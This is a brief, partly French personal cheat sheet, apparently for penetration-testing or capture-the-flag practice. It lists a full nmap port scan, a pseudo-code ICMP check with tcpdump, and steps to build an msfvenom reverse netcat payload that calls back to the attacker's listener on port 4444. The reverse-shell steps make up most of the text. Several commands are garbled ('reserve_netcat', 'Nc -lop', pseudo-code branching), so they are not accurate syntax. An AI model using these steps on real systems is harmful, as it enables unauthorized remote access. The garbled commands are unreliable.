
Nmap all port: nmap -p- ip -vv

If (Port == TCP)
{
	sudo tcpdump ip proto \\ icmp -I tun0
}
Else
{
	Test -> ping local_ip -c 1
}

Créer Payload:
- Msfvenom -p cmd/unix/reserve_netcat lhost local_ip lport 4444 R
- Nc -lop 4444
- Netcat ip_cible port_cible

.run payload